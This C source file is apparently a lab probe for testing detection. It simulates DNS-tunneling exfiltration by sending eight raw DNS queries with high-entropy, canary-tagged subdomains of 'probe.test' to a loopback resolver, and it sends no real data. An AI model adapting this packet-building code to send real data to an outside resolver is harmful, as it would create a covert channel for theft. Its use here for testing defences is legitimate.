// C2-01 — DNS tunneling (high-entropy subdomain queries) (lab probe)
// Builds raw DNS A-query packets whose QNAME is a high-entropy subdomain of a
// canary base domain and sends them over UDP to port 53 — the DNS-exfil pattern.
// Uses raw sendto (no getaddrinfo), so it never blocks on resolution and needs no
// network: the detectable act is the volume of UDP/53 datagrams with high-entropy
// QNAMEs. Targets loopback 127.0.0.1 so nothing leaves the host.
//
// Build: gcc -O2 -o /tmp/c2_01 c2_01_dns_tunnel.c
// Run:   /tmp/c2_01 <canary>
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/in.h>

// Encode "label.label.…" into DNS QNAME wire format (len-prefixed labels, 0 term).
static int encode_qname(unsigned char *out, const char *name) {
    int o = 0; const char *p = name;
    while (*p) {
        const char *dot = strchr(p, '.');
        int len = dot ? (int)(dot - p) : (int)strlen(p);
        out[o++] = (unsigned char)len;
        memcpy(out + o, p, len); o += len;
        if (!dot) break;
        p = dot + 1;
    }
    out[o++] = 0;
    return o;
}

int main(int argc, char **argv) {
    const char *canary = argc > 1 ? argv[1] : "nocanary";

    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) { perror("socket"); return 2; }
    struct sockaddr_in d; memset(&d, 0, sizeof d);
    d.sin_family = AF_INET; d.sin_port = htons(53);
    inet_pton(AF_INET, "127.0.0.1", &d.sin_addr);     // loopback resolver, no egress

    int sent = 0;
    for (int i = 0; i < 8; i++) {
        char qname[256];
        snprintf(qname, sizeof qname, "s%02x%02x%02x-xfp_%s.probe.test",
                 (i * 37) & 0xff, (i * 91) & 0xff, (i * 13) & 0xff, canary);
        unsigned char pkt[512];
        // 12-byte DNS header: id, flags(RD), qdcount=1, others 0.
        memset(pkt, 0, 12);
        pkt[0] = i; pkt[1] = 0x42; pkt[2] = 0x01; pkt[5] = 0x01;
        int o = 12;
        o += encode_qname(pkt + o, qname);
        pkt[o++] = 0; pkt[o++] = 1;    // QTYPE  A
        pkt[o++] = 0; pkt[o++] = 1;    // QCLASS IN
        if (sendto(s, pkt, o, 0, (struct sockaddr *)&d, sizeof d) > 0) sent++;
    }
    close(s);
    printf("CANARY=xfp_%s C2-01 DNS tunneling sent %d high-entropy UDP/53 queries\n",
           canary, sent);
    printf("xfp_%s DNS-tunnel C2 pattern OK\n", canary);
    return sent > 0 ? 0 : 1;
}
